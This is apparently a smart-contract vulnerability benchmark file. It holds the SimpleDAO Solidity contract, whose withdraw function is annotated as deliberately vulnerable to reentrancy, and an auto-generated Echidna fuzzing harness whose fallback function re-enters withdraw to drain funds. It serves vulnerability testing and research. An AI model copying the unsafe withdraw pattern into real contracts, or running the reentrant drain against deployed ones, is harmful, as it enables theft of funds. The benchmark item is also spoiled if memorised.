/*
 * @source: http://blockchain.unica.it/projects/ethereum-survey/attacks.html#simpledao
 * @author: -
 * @vulnerable_at_lines: 19
 */

pragma solidity ^0.4.2;

contract SimpleDAO {
  mapping (address => uint) public credit;

  function donate(address to) payable {
    credit[to] += msg.value;
  }

  function withdraw(uint amount) {
    if (credit[msg.sender]>= amount) {
      // <yes> <report> REENTRANCY
      bool res = msg.sender.call.value(amount)();
      credit[msg.sender]-=amount;
    }
  }

  function queryCredit(address to) returns (uint){
    return credit[to];
  }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
pragma solidity ^0.4.2;

contract EchidnaHarness {
    SimpleDAO public dao;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        dao = new SimpleDAO();
        dao.donate.value(1 ether)(address(this)); // attacker deposits 1 ETH
        deposited = 1 ether;
    }

    function attack() public {
        dao.withdraw(1 ether);
        assert(withdrawn <= deposited); // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(dao).balance >= 1 ether) {
            dao.withdraw(1 ether); // re-enter before balance is decremented
        }
    }
}
